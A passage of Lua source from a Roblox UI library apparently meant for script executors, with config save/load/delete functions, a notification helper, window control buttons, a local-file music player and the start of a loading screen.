				pcall(entry.api.Set, entry.api, value)
			end
		end
		return true
	end

	local function hasFileApi()
		return type(writefile) == "function" and type(readfile) == "function"
	end
	local function writeLarge(path, data)
		if #data <= 16384 or type(appendfile) ~= "function" then
			writefile(path, data)
			return
		end
		writefile(path, string.sub(data, 1, 16384))
		for i = 16384 + 1, #data, 16384 do
			appendfile(path, string.sub(data, i, i + 16384 - 1))
		end
	end
	Library.WriteFile = writeLarge
	local function ensureConfigFolder()
		if type(makefolder) ~= "function" or type(isfolder) ~= "function" then
			return
		end
		local path = ""
		for _, part in ipairs((string.split(Library.ConfigFolder, "/"))) do
			if part == "" then
				continue
			end
			path = (path == "") and part or (path .. "/" .. part)
			if not isfolder(path) then
				pcall(makefolder, path)
			end
		end
	end
	local function configPath(name)
		name = tostring(name or "default"):gsub("[^%w%-_ ]", "")
		if name == "" then
			name = "default"
		end
		return Library.ConfigFolder .. "/" .. name .. ".json"
	end

	function Library:SaveConfig(name)
		if not hasFileApi() then
			warn("[Oxidelib] SaveConfig requires an executor file API (writefile)")
			return false
		end
		ensureConfigFolder()
		local ok, encoded = pcall(function()
			return HttpService:JSONEncode(Library:GetConfig())
		end)
		if not ok then
			warn("[Oxidelib] SaveConfig failed to encode config")
			return false
		end
		if not pcall(writeLarge, configPath(name), encoded) then
			warn("[Oxidelib] SaveConfig failed to write file")
			return false
		end
		return true
	end

	function Library:LoadConfig(name)
		if not hasFileApi() then
			warn("[Oxidelib] LoadConfig requires an executor file API (readfile)")
			return false
		end
		local path = configPath(name)
		if type(isfile) == "function" and not isfile(path) then
			return false
		end
		local ok, raw = pcall(readfile, path)
		if not ok or not raw then
			return false
		end
		local decoded, data = pcall(function()
			return HttpService:JSONDecode(raw)
		end)
		if not decoded then
			warn("[Oxidelib] LoadConfig failed to decode config")
			return false
		end
		return Library:LoadConfigData(data)
	end

	function Library:ListConfigs()
		local out = {}
		if type(listfiles) ~= "function" then
			return out
		end
		ensureConfigFolder()
		local ok, files = pcall(listfiles, Library.ConfigFolder)
		if not ok or type(files) ~= "table" then
			return out
		end
		for _, file in ipairs(files) do
			local name = string.match(tostring(file), "([^/\\]+)%.json$")
			if name then
				table.insert(out, name)
			end
		end
		return out
	end

	function Library:DeleteConfig(name)
		if type(delfile) ~= "function" then
			return false
		end
		local path = configPath(name)
		if type(isfile) == "function" and not isfile(path) then
			return false
		end
		return (pcall(delfile, path))
	end

	function Library:Notify(opts)
		for index = #Library._windowObjects, 1, -1 do
			local window = Library._windowObjects[index]
			if window and window.ScreenGui and window.ScreenGui.Parent then
				return window:Notify(opts)
			end
		end
		warn("[Oxidelib] create a window before calling Library:Notify")
		return nil
	end
	function Library:Notification(opts)
		return self:Notify(opts)
	end

	function Library:DestroyAll()
		for _, screenGui in ipairs((table.clone(Library._windows))) do
			if screenGui then
				screenGui:Destroy()
			end
		end
		table.clear(Library._windows)
		table.clear(Library._windowObjects or {})
		table.clear(Library.Flags)
	end

	local CONTROL_RED = Color3.fromRGB(232, 72, 85)
	local function windowControls(parent, zindex, position)
		local pill = make("Frame", {
			Name = "CornerControls",
			AnchorPoint = Vector2.new(1, 0),
			Position = position,
			Size = UDim2.fromOffset(52, 24),
			BackgroundColor3 = C.CardBg,
			BackgroundTransparency = 0.1,
			ZIndex = zindex,
			Parent = parent,
		})
		corner(pill, 8)
		stroke(pill, C.Border)
		make("UIGradient", {
			Rotation = 90,
			Color = ColorSequence.new(Color3.new(1, 1, 1), Color3.fromRGB(214, 214, 214)),
			Parent = pill,
		})
		local function button(name, x, hot, icon)
			local color = hot or C.Accent
			local btn = make("TextButton", {
				Name = name,
				Text = "",
				AnchorPoint = Vector2.new(0, 0.5),
				Position = UDim2.new(0, x, 0.5, 0),
				Size = UDim2.fromOffset(22, 18),
				BackgroundColor3 = color,
				BackgroundTransparency = 1,
				ZIndex = zindex + 1,
				Parent = pill,
			})
			btn:SetAttribute("Theme_BackgroundColor3", nil)
			corner(btn, 6)
			local scale = make("UIScale", { Parent = btn })
			local glow = make("UIStroke", { Color = color, Thickness = 1.5, Transparency = 1, Parent = btn })
			glow:SetAttribute("Theme_Color", nil)
			local lines = {}
			for _, bar in ipairs(icon) do
				local l = make("Frame", {
					AnchorPoint = Vector2.new(0.5, 0.5),
					Position = UDim2.fromScale(0.5, 0.5),
					Size = UDim2.fromOffset(bar[1], 2),
					Rotation = bar[2],
					BackgroundColor3 = C.TextGray,
					ZIndex = zindex + 2,
					Parent = btn,
				})
				corner(l, 1)
				table.insert(lines, l)
			end
			local over = false
			local function look()
				color = hot or C.Accent
				tween(btn, { BackgroundColor3 = color, BackgroundTransparency = over and (hot and 0 or 0.72) or 1 })
				tween(glow, { Color = color, Transparency = over and (hot and 0.45 or 0.6) or 1 })
				for _, l in ipairs(lines) do
					tween(l, { BackgroundColor3 = over and (hot and Color3.new(1, 1, 1) or C.Accent) or C.TextGray })
				end
			end
			btn.MouseEnter:Connect(function()
				over = true
				look()
			end)
			btn.MouseLeave:Connect(function()
				over = false
				look()
				tween(scale, { Scale = 1 })
			end)
			btn.MouseButton1Down:Connect(function()
				tween(scale, { Scale = 0.86 })
			end)
			btn.MouseButton1Up:Connect(function()
				tween(scale, { Scale = 1 })
			end)
			return btn
		end
		return pill, button("Minimize", 3, nil, { { 9, 0 } }), (button("Close", 27, CONTROL_RED, { { 10, 45 }, { 10, -45 } }))
	end

	local function buildMusicPlayer(cfg)
		local screenGui = cfg.screenGui
		local profileWidth = cfg.profileWidth
		local bottomMargin = cfg.bottomMargin
		local panelGap = cfg.panelGap
		local musicToggleBtn = cfg.toggleBtn
		local musicToggleIcon = cfg.toggleIcon
		local musicConns = cfg.conns

		local MUSIC_FOLDER = tostring((cfg.opts or {}).MusicFolder or "OxidelibMusic")
		local musicWidth = profileWidth
		local musicOpenPos = UDim2.new(1, -18, 1, -(bottomMargin + 382 + panelGap))
		local musicClosedPos = UDim2.new(1, musicWidth + 28, 1, -(bottomMargin + 382 + panelGap))
		local musicOpen = false
		local minimized = false

		local SoundService = game:GetService("SoundService")
		local musicSound = Instance.new("Sound")
		musicSound.Name = "OxidelibMusicPlayer"
		musicSound.Volume = 0.5
		musicSound.Looped = false
		pcall(function()
			musicSound.Parent = SoundService
		end)

		local fsList = (typeof(listfiles) == "function") and listfiles or nil
		local fsIsFolder = (typeof(isfolder) == "function") and isfolder or nil
		local fsMakeFolder = (typeof(makefolder) == "function") and makefolder or nil
		local assetLoader = (typeof(getcustomasset) == "function" and getcustomasset) or (typeof(getsynasset) == "function" and getsynasset) or nil
		if fsMakeFolder and fsIsFolder and not fsIsFolder(MUSIC_FOLDER) then
			pcall(fsMakeFolder, MUSIC_FOLDER)
		end

		local tracks = {}
		local currentIndex = 0
		local isPlaying = false
		local function baseName(p)
			local n = string.match(tostring(p), "[^/\\]+$") or tostring(p)
			return (string.gsub(n, "%.[%w]+$", ""))
		end
		local function fmtTime(t)
			t = math.max(0, math.floor(t or 0))
			return string.format("%d:%02d", math.floor(t / 60), t % 60)
		end

		local musicPanel = make("CanvasGroup", {
			Name = "MusicPlayer",
			AnchorPoint = Vector2.new(1, 1),
			Position = musicClosedPos,
			Size = UDim2.fromOffset(musicWidth, 384),
			BackgroundColor3 = C.CardBg,
			GroupTransparency = 1,
			ClipsDescendants = true,
			ZIndex = 150,
			Parent = screenGui,
		})
		corner(musicPanel, 14)

		make("TextLabel", {
			Text = "MUSIC PLAYER",
			Font = Enum.Font.GothamBold,
			TextSize = 13,
			TextColor3 = C.White,
			TextXAlignment = Enum.TextXAlignment.Left,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(16, 12),
			Size = UDim2.new(1, -70, 0, 18),
			ZIndex = 152,
			Parent = musicPanel,
		})
		local subLabel = make("TextLabel", {
			Text = MUSIC_FOLDER,
			Font = Enum.Font.Gotham,
			TextSize = 10,
			TextColor3 = C.TextDim,
			TextXAlignment = Enum.TextXAlignment.Left,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(16, 30),
			Size = UDim2.new(1, -70, 0, 14),
			ZIndex = 152,
			Parent = musicPanel,
		})
		make("Frame", { Position = UDim2.new(0, 16, 0, 48), Size = UDim2.new(1, -32, 0, 1), BackgroundColor3 = C.Border, ZIndex = 151, Parent = musicPanel })
		local _, minimizeBtn, musicCloseBtn = windowControls(musicPanel, 152, UDim2.new(1, -12, 0, 12))

		local npTitle = make("TextLabel", {
			Text = "Nothing playing",
			Font = Enum.Font.GothamBold,
			TextSize = 14,
			TextColor3 = C.White,
			TextXAlignment = Enum.TextXAlignment.Left,
			TextTruncate = Enum.TextTruncate.AtEnd,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(16, 58),
			Size = UDim2.new(1, -32, 0, 18),
			ZIndex = 152,
			Parent = musicPanel,
		})
		local npSub = make("TextLabel", {
			Text = "Add audio to the " .. MUSIC_FOLDER .. " folder",
			Font = Enum.Font.GothamMedium,
			TextSize = 11,
			TextColor3 = C.TextGray,
			TextXAlignment = Enum.TextXAlignment.Left,
			TextTruncate = Enum.TextTruncate.AtEnd,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(16, 78),
			Size = UDim2.new(1, -32, 0, 15),
			ZIndex = 152,
			Parent = musicPanel,
		})

		local progBg = make("Frame", { Position = UDim2.fromOffset(16, 104), Size = UDim2.new(1, -32, 0, 5), BackgroundColor3 = C.TrackBg, ZIndex = 152, Parent = musicPanel })
		corner(progBg, 3)
		local progFill = make("Frame", { Size = UDim2.new(0, 0, 1, 0), BackgroundColor3 = C.Accent, ZIndex = 153, Parent = progBg })
		corner(progFill, 3)
		local progKnob = make("Frame", {
			AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.new(0, 0, 0.5, 0),
			Size = UDim2.fromOffset(10, 10),
			BackgroundColor3 = C.KnobAccent,
			ZIndex = 154,
			Parent = progBg,
		})
		circle(progKnob)
		stroke(progKnob, C.Accent, 2)
		local curTime = make("TextLabel", {
			Text = "0:00",
			Font = Enum.Font.GothamMedium,
			TextSize = 10,
			TextColor3 = C.TextDim,
			TextXAlignment = Enum.TextXAlignment.Left,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(16, 114),
			Size = UDim2.fromOffset(60, 12),
			ZIndex = 152,
			Parent = musicPanel,
		})
		local totTime = make("TextLabel", {
			Text = "0:00",
			Font = Enum.Font.GothamMedium,
			TextSize = 10,
			TextColor3 = C.TextDim,
			TextXAlignment = Enum.TextXAlignment.Right,
			AnchorPoint = Vector2.new(1, 0),
			Position = UDim2.new(1, -16, 0, 114),
			Size = UDim2.fromOffset(60, 12),
			ZIndex = 152,
			Parent = musicPanel,
		})

		local ctl = make("Frame", { Position = UDim2.fromOffset(0, 132), Size = UDim2.new(1, 0, 0, 48), BackgroundTransparency = 1, ZIndex = 152, Parent = musicPanel })
		make("UIListLayout", {
			FillDirection = Enum.FillDirection.Horizontal,
			HorizontalAlignment = Enum.HorizontalAlignment.Center,
			VerticalAlignment = Enum.VerticalAlignment.Center,
			Padding = UDim.new(0, 16),
			Parent = ctl,
		})
		local function iconBtn(imgId, btnSize, imgSize, order)
			local b = make("TextButton", { Text = "", BackgroundTransparency = 1, Size = UDim2.fromOffset(btnSize, btnSize), LayoutOrder = order, ZIndex = 153, Parent = ctl })
			local img = make("ImageLabel", {
				Image = imgId,
				ImageColor3 = C.TextGray,
				BackgroundTransparency = 1,
				AnchorPoint = Vector2.new(0.5, 0.5),
				Position = UDim2.fromScale(0.5, 0.5),
				Size = UDim2.fromOffset(imgSize, imgSize),
				ScaleType = Enum.ScaleType.Fit,
				ZIndex = 154,
				Parent = b,
			})
			b.MouseEnter:Connect(function()
				tween(img, { ImageColor3 = C.White })
			end)
			b.MouseLeave:Connect(function()
				tween(img, { ImageColor3 = C.TextGray })
			end)
			return b, img
		end
		local prevBtn = iconBtn("rbxassetid://79890332995329", 40, 54, 1)
		local playBtn = make("TextButton", { Text = "", BackgroundTransparency = 1, Size = UDim2.fromOffset(52, 52), LayoutOrder = 2, ZIndex = 153, Parent = ctl })
		local playImg = make("ImageLabel", {
			Image = "rbxassetid://10269757325",
			ImageColor3 = C.Accent,
			BackgroundTransparency = 1,
			AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.fromScale(0.5, 0.5),
			Size = UDim2.fromOffset(34, 34),
			ScaleType = Enum.ScaleType.Fit,
			ZIndex = 154,
			Parent = playBtn,
		})
		local pauseHolder = make("Frame", {
			BackgroundTransparency = 1,
			AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.fromScale(0.5, 0.5),
			Size = UDim2.fromOffset(16, 18),
			Visible = false,
			ZIndex = 154,
			Parent = playBtn,
		})
		corner(make("Frame", { Size = UDim2.fromOffset(5, 18), Position = UDim2.fromOffset(1, 0), BackgroundColor3 = C.Accent, ZIndex = 155, Parent = pauseHolder }), 2)
		corner(make("Frame", { Size = UDim2.fromOffset(5, 18), Position = UDim2.fromOffset(10, 0), BackgroundColor3 = C.Accent, ZIndex = 155, Parent = pauseHolder }), 2)
		local nextBtn = iconBtn("rbxassetid://15946567603", 40, 30, 3)

		local volRow = make("Frame", { Position = UDim2.fromOffset(16, 190), Size = UDim2.new(1, -32, 0, 16), BackgroundTransparency = 1, ZIndex = 152, Parent = musicPanel })
		make("TextLabel", {
			Text = "VOL",
			Font = Enum.Font.GothamBold,
			TextSize = 9,
			TextColor3 = C.TextDim,
			TextXAlignment = Enum.TextXAlignment.Left,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(0, 2),
			Size = UDim2.fromOffset(26, 12),
			ZIndex = 153,
			Parent = volRow,
		})
		local volBg = make(
			"Frame",
			{ AnchorPoint = Vector2.new(0, 0.5), Position = UDim2.new(0, 30, 0.5, 0), Size = UDim2.new(1, -30, 0, 5), BackgroundColor3 = C.TrackBg, ZIndex = 152, Parent = volRow }
		)
		corner(volBg, 3)
		local volFill = make("Frame", { Size = UDim2.new(0.5, 0, 1, 0), BackgroundColor3 = C.Accent, ZIndex = 153, Parent = volBg })
		corner(volFill, 3)
		local volKnob = make("Frame", {
			AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.new(0.5, 0, 0.5, 0),
			Size = UDim2.fromOffset(10, 10),
			BackgroundColor3 = C.KnobAccent,
			ZIndex = 154,
			Parent = volBg,
		})
		circle(volKnob)
		stroke(volKnob, C.Accent, 2)

		local plLabel = make("TextLabel", {
			Text = "PLAYLIST",
			Font = Enum.Font.GothamBold,
			TextSize = 10,
			TextColor3 = C.TextDim,
			TextXAlignment = Enum.TextXAlignment.Left,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(18, 216),
			Size = UDim2.fromOffset(120, 14),
			ZIndex = 152,
			Parent = musicPanel,
		})
		local refreshBtn = make("TextButton", {
			Text = "",
			AnchorPoint = Vector2.new(1, 0.5),
			Position = UDim2.new(1, -16, 0, 223),
			Size = UDim2.fromOffset(22, 22),
			BackgroundColor3 = C.Element,
			ZIndex = 152,
			Parent = musicPanel,
		})
		corner(refreshBtn, 7)
		stroke(refreshBtn, C.Border)
		local refreshIcon = make("ImageLabel", {
			Image = ICONS.refresh,
			ImageColor3 = C.TextGray,
			BackgroundTransparency = 1,
			AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.fromScale(0.5, 0.5),
			Size = UDim2.fromOffset(13, 13),
			ZIndex = 153,
			Parent = refreshBtn,
		})

		local list = make("ScrollingFrame", {
			Position = UDim2.fromOffset(16, 238),
			Size = UDim2.new(1, -32, 1, -254),
			BackgroundColor3 = C.WindowBg,
			ScrollBarThickness = 3,
			ScrollBarImageColor3 = C.Border,
			CanvasSize = UDim2.new(),
			AutomaticCanvasSize = Enum.AutomaticSize.Y,
			ZIndex = 152,
			Parent = musicPanel,
		})
		corner(list, 11)
		pad(list, 6, 6, 6, 6)
		make("UIListLayout", { Padding = UDim.new(0, 5), SortOrder = Enum.SortOrder.LayoutOrder, Parent = list })
		local emptyLbl = make("TextLabel", {
			Text = "No tracks — drop audio files in the\n" .. MUSIC_FOLDER .. " folder, then hit refresh",
			Font = Enum.Font.GothamMedium,
			TextSize = 11,
			TextColor3 = C.TextDim,
			BackgroundTransparency = 1,
			AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.fromScale(0.5, 0.5),
			Size = UDim2.new(1, -20, 0, 40),
			ZIndex = 153,
			Parent = list,
		})

		local lowerEls = { volRow, plLabel, refreshBtn, list }

		local rows = {}
		local refreshPlaylist, playIndex, updateNowPlaying

		function updateNowPlaying()
			local t = tracks[currentIndex]
			if t then
				npTitle.Text = t.name
				npSub.Text = isPlaying and "Now playing" or "Paused"
			else
				npTitle.Text = "Nothing playing"
				npSub.Text = (#tracks > 0) and "Select a track" or ("Add audio to the " .. MUSIC_FOLDER .. " folder")
			end
			playImg.Visible = not isPlaying
			pauseHolder.Visible = isPlaying
		end

		function refreshPlaylist()
			for _, r in pairs(rows) do
				r:Destroy()
			end
			table.clear(rows)
			emptyLbl.Visible = (#tracks == 0)
			for i, t in ipairs(tracks) do
				local active = (i == currentIndex)
				local row = make(
					"TextButton",
					{ Text = "", Size = UDim2.new(1, 0, 0, 38), BackgroundColor3 = active and C.ElementHover or C.Element, LayoutOrder = i, ZIndex = 153, Parent = list }
				)
				corner(row, 9)
				if active then
					stroke(row, C.Accent, 1)
				end
				local num = make(
					"Frame",
					{ Position = UDim2.fromOffset(7, 6), Size = UDim2.fromOffset(26, 26), BackgroundColor3 = active and C.Accent or C.CardBg, ZIndex = 154, Parent = row }
				)
				corner(num, 8)
				make("TextLabel", {
					Text = tostring(i),
					Font = Enum.Font.GothamBold,
					TextSize = 11,
					TextColor3 = active and C.AccentText or C.TextGray,
					BackgroundTransparency = 1,
					Size = UDim2.fromScale(1, 1),
					ZIndex = 155,
					Parent = num,
				})
				make("TextLabel", {
					Text = t.name,
					Font = Enum.Font.GothamMedium,
					TextSize = 12,
					TextColor3 = active and C.White or C.TextGray,
					TextXAlignment = Enum.TextXAlignment.Left,
					TextTruncate = Enum.TextTruncate.AtEnd,
					BackgroundTransparency = 1,
					Position = UDim2.fromOffset(42, 0),
					Size = UDim2.new(1, -76, 1, 0),
					ZIndex = 154,
					Parent = row,
				})
				local rm = make("TextButton", {
					Text = "",
					AnchorPoint = Vector2.new(1, 0.5),
					Position = UDim2.new(1, -8, 0.5, 0),
					Size = UDim2.fromOffset(20, 20),
					BackgroundTransparency = 1,
					ZIndex = 155,
					Parent = row,
				})
				local x1 = make("Frame", {
					AnchorPoint = Vector2.new(0.5, 0.5),
					Position = UDim2.fromScale(0.5, 0.5),
					Size = UDim2.fromOffset(11, 2),
					BackgroundColor3 = C.TextDim,
					Rotation = 45,
					ZIndex = 156,
					Parent = rm,
				})
				corner(x1, 1)
				local x2 = make("Frame", {
					AnchorPoint = Vector2.new(0.5, 0.5),
					Position = UDim2.fromScale(0.5, 0.5),
					Size = UDim2.fromOffset(11, 2),
					BackgroundColor3 = C.TextDim,
					Rotation = -45,
					ZIndex = 156,
					Parent = rm,
				})
				corner(x2, 1)
				row.MouseEnter:Connect(function()
					if currentIndex ~= i then
						tween(row, { BackgroundColor3 = C.ElementHover })
					end
				end)
				row.MouseLeave:Connect(function()
					if currentIndex ~= i then
						tween(row, { BackgroundColor3 = C.Element })
					end
				end)
				rm.MouseEnter:Connect(function()
					tween(x1, { BackgroundColor3 = C.White })
					tween(x2, { BackgroundColor3 = C.White })
				end)
				rm.MouseLeave:Connect(function()
					tween(x1, { BackgroundColor3 = C.TextDim })
					tween(x2, { BackgroundColor3 = C.TextDim })
				end)
				row.MouseButton1Click:Connect(function()
					playIndex(i)
				end)
				rm.MouseButton1Click:Connect(function()
					table.remove(tracks, i)
					if currentIndex == i then
						pcall(function()
							musicSound:Stop()
						end)
						isPlaying = false
						currentIndex = 0
					elseif currentIndex > i then
						currentIndex = currentIndex - 1
					end
					updateNowPlaying()
					refreshPlaylist()
				end)
				rows[i] = row
			end
		end

		function playIndex(i)
			if #tracks == 0 then
				return
			end
			if i < 1 then
				i = #tracks
			elseif i > #tracks then
				i = 1
			end
			local t = tracks[i]
			if not t.id and assetLoader then
				local ok, res = pcall(assetLoader, t.path)
				if ok and res then
					t.id = res
				end
			end
			if not t.id then
				currentIndex = i
				npTitle.Text = t.name
				npSub.Text = assetLoader and "Couldn't load file" or "Asset loader unavailable"
				isPlaying = false
				updateNowPlaying()
				refreshPlaylist()
				return
			end
			currentIndex = i
			musicSound.SoundId = t.id
			musicSound.TimePosition = 0
			pcall(function()
				musicSound:Play()
			end)
			isPlaying = true
			updateNowPlaying()
			refreshPlaylist()
		end

		local function togglePlay()
			if #tracks == 0 then
				return
			end
			if currentIndex == 0 then
				playIndex(1)
				return
			end
			if isPlaying then
				pcall(function()
					musicSound:Pause()
				end)
				isPlaying = false
			else
				pcall(function()
					musicSound:Resume()
				end)
				isPlaying = true
			end
			updateNowPlaying()
			refreshPlaylist()
		end
		local function nextTrack()
			if #tracks == 0 then
				return
			end
			playIndex(currentIndex + 1)
		end
		local function prevTrack()
			if #tracks == 0 then
				return
			end
			if musicSound.TimePosition > 3 then
				musicSound.TimePosition = 0
			else
				playIndex(currentIndex - 1)
			end
		end
		local function rescan()
			if not (fsList and fsIsFolder) then
				npSub.Text = "File API unavailable"
				updateNowPlaying()
				refreshPlaylist()
				return
			end
			if fsMakeFolder and not fsIsFolder(MUSIC_FOLDER) then
				pcall(fsMakeFolder, MUSIC_FOLDER)
			end
			local prev = tracks[currentIndex]
			tracks = {}
			currentIndex = 0
			if fsIsFolder(MUSIC_FOLDER) then
				local ok, files = pcall(fsList, MUSIC_FOLDER)
				if ok and files then
					for _, f in ipairs(files) do
						local lf = string.lower(f)
						if not (lf:sub(-4) == ".mp3" or lf:sub(-4) == ".ogg" or lf:sub(-4) == ".wav" or lf:sub(-5) == ".flac") then
							continue
						end
						table.insert(tracks, { name = baseName(f), path = f })
						if prev and prev.path == f then
							currentIndex = #tracks
						end
					end
				end
			end
			updateNowPlaying()
			refreshPlaylist()
		end

		local function setVol(f)
			f = math.clamp(f, 0, 1)
			musicSound.Volume = f
			volFill.Size = UDim2.new(f, 0, 1, 0)
			volKnob.Position = UDim2.new(f, 0, 0.5, 0)
		end
		setVol(0.5)
		local volDrag, seekDrag = false, false
		volBg.InputBegan:Connect(function(i)
			if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
				volDrag = true
				setVol((i.Position.X - volBg.AbsolutePosition.X) / math.max(1, volBg.AbsoluteSize.X))
			end
		end)
		volBg.InputEnded:Connect(function(i)
			if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
				volDrag = false
			end
		end)
		progBg.InputBegan:Connect(function(i)
			if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
				seekDrag = true
			end
		end)
		progBg.InputEnded:Connect(function(i)
			if not (i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch) then
				return
			end
			if seekDrag and musicSound.TimeLength > 0 then
				musicSound.TimePosition = math.clamp((i.Position.X - progBg.AbsolutePosition.X) / math.max(1, progBg.AbsoluteSize.X), 0, 1) * musicSound.TimeLength
			end
			seekDrag = false
		end)
		table.insert(
			musicConns,
			UserInputService.InputChanged:Connect(function(i)
				if i.UserInputType ~= Enum.UserInputType.MouseMovement and i.UserInputType ~= Enum.UserInputType.Touch then
					return
				end
				if volDrag then
					setVol((i.Position.X - volBg.AbsolutePosition.X) / math.max(1, volBg.AbsoluteSize.X))
				end
				if seekDrag then
					local f = math.clamp((i.Position.X - progBg.AbsolutePosition.X) / math.max(1, progBg.AbsoluteSize.X), 0, 1)
					progFill.Size = UDim2.new(f, 0, 1, 0)
					progKnob.Position = UDim2.new(f, 0, 0.5, 0)
				end
			end)
		)

		playBtn.MouseButton1Click:Connect(togglePlay)
		nextBtn.MouseButton1Click:Connect(nextTrack)
		prevBtn.MouseButton1Click:Connect(prevTrack)
		refreshBtn.MouseButton1Click:Connect(rescan)
		refreshBtn.MouseEnter:Connect(function()
			tween(refreshBtn, { BackgroundColor3 = C.ElementHover })
			tween(refreshIcon, { ImageColor3 = C.White })
		end)
		refreshBtn.MouseLeave:Connect(function()
			tween(refreshBtn, { BackgroundColor3 = C.Element })
			tween(refreshIcon, { ImageColor3 = C.TextGray })
		end)
		table.insert(
			musicConns,
			musicSound.Ended:Connect(function()
				nextTrack()
			end)
		)
		table.insert(
			musicConns,
			RunService.RenderStepped:Connect(function()
				if not (musicPanel and musicPanel.Parent) or not musicOpen then
					return
				end
				local len = musicSound.TimeLength
				if not (isPlaying and len and len > 0) then
					return
				end
				if not seekDrag then
					local f = math.clamp(musicSound.TimePosition / len, 0, 1)
					progFill.Size = UDim2.new(f, 0, 1, 0)
					progKnob.Position = UDim2.new(f, 0, 0.5, 0)
				end
				curTime.Text = fmtTime(musicSound.TimePosition)
				totTime.Text = fmtTime(len)
			end)
		)
		table.insert(musicConns, {
			Disconnect = function()
				pcall(function()
					musicSound:Stop()
					musicSound:Destroy()
				end)
			end,
		})

		local function setMinimized(m)
			minimized = (m == true)
			for _, e in ipairs(lowerEls) do
				e.Visible = not minimized
			end
			TweenService:Create(musicPanel, PROFILE_TWEEN, { Size = UDim2.fromOffset(musicWidth, minimized and 190 or 384) }):Play()
		end
		minimizeBtn.MouseButton1Click:Connect(function()
			setMinimized(not minimized)
		end)

		local function setMusicVisible(v, instant)
			musicOpen = (v == true)
			local tp = musicOpen and musicOpenPos or musicClosedPos
			local tr = musicOpen and 0 or 1
			if instant then
				musicPanel.Position = tp
				musicPanel.GroupTransparency = tr
			else
				TweenService:Create(musicPanel, PROFILE_TWEEN, { Position = tp, GroupTransparency = tr }):Play()
			end
			if musicToggleBtn then
				musicToggleBtn.BackgroundColor3 = musicOpen and C.PillActive or C.Element
			end
			if musicToggleIcon then
				musicToggleIcon.ImageColor3 = musicOpen and C.Accent or C.TextGray
			end
			if musicOpen and #tracks == 0 then
				rescan()
			end
		end
		local function toggleMusic()
			setMusicVisible(not musicOpen)
		end
		local function closeMusic(instant)
			setMusicVisible(false, instant)
		end
		musicCloseBtn.MouseButton1Click:Connect(function()
			setMusicVisible(false)
		end)

		if musicToggleBtn then
			musicToggleBtn.MouseEnter:Connect(function()
				if not musicOpen then
					tween(musicToggleBtn, { BackgroundColor3 = C.ElementHover })
				end
			end)
			musicToggleBtn.MouseLeave:Connect(function()
				tween(musicToggleBtn, { BackgroundColor3 = musicOpen and C.PillActive or C.Element })
			end)
		end

		rescan()
		updateNowPlaying()
		return toggleMusic, closeMusic
	end

	local function buildLoadingScreen(screenGui, opts, windowSize)
		local duration = math.clamp(tonumber(opts.LoadingDuration) or 2.65, 1.5, 8)
		local overlay = math.clamp(tonumber(opts.LoadingOverlayTransparency) or 0.35, 0, 0.9)
		local white, black = Color3.new(1, 1, 1), Color3.new(0, 0, 0)
		local started = os.clock()
		local L = { motionDone = false, deadline = started + duration + 4 }

		local shot
		if opts.LoadingBackground == false then
			shot = false
		else
			task.spawn(function()
				local note = BG.readNote()
				local source = type(note.source) == "string" and note.source or ""
				local target = Vector2.new(math.max(1, windowSize.X.Offset), math.max(1, windowSize.Y.Offset))
				local ok, result = false, nil
				if source ~= "" then
					ok, result = pcall(BG.resolve, source, { CacheOnly = true }, target, function() end, function()
						return not L.gone
					end)
				end
				if not (ok and type(result) == "table" and type(result.ids) == "table" and #result.ids > 0) then
					shot = false
					return
				end
				result.scale = BG.scaleMode(note.scale) or "Crop"
				result.speed = math.clamp(tonumber(note.speed) or 1, 0, 10)
				shot = result
				local accent = BG.toColor(result.accent)
				if accent and note.match ~= false then
					BG.previewAccent = accent
					BG.syncAccent()
				end
			end)
		end

		local function untag(inst)
			for name in pairs(inst:GetAttributes()) do
				if string.sub(name, 1, 6) == "Theme_" then
					inst:SetAttribute(name, nil)
				end
			end
		end

		local layer = make("CanvasGroup", {
			Name = "StartupLoader",
			Size = UDim2.fromScale(1, 1),
			BackgroundColor3 = black,
			BackgroundTransparency = 1,
			GroupTransparency = 0,
			ZIndex = 500,
			Parent = screenGui,
		})
		L.layer = layer

		if opts.LoadingBlur ~= false then
			L.blur = Instance.new("BlurEffect")
			L.blur.Size = 0
			pcall(function()
				L.blur.Parent = game:GetService("Lighting")
			end)
		end
		if opts.LoadingSound then
			local sound = Instance.new("Sound")
			sound.SoundId = normalizeAssetId(opts.LoadingSound)
			sound.Volume = 0
			sound.Looped = false
			sound.TimePosition = tonumber(opts.LoadingSoundStart) or 0
			pcall(function()
				sound.Parent = game:GetService("SoundService")
			end)
			L.sound = sound
		end

		local wash = make("Frame", { Size = UDim2.fromScale(1, 1), BackgroundColor3 = white, BackgroundTransparency = 1, ZIndex = 501, Parent = layer })
		make("UIGradient", {
			Rotation = 90,
			Transparency = NumberSequence.new({
				NumberSequenceKeypoint.new(0, 1),
				NumberSequenceKeypoint.new(0.5, 0.94),
				NumberSequenceKeypoint.new(1, 0.72),
			}),
			Parent = wash,
		})

		local content = make("Frame", {
			AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.fromScale(0.5, 0.5),
			Size = UDim2.fromOffset(620, 470),
			BackgroundTransparency = 1,
			ZIndex = 502,
			Parent = layer,
		})
		local fit = make("UIScale", { Parent = content })
		local cam = Workspace.CurrentCamera
		local view = cam and cam.ViewportSize or Vector2.new(1280, 720)
		fit.Scale = math.clamp(math.min(view.X * 0.92 / 620, view.Y * 0.86 / 470), 0.35, 1)
		local stage = make("Frame", {
			AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.fromScale(0.5, 0.5),
			Size = UDim2.fromScale(1, 1),
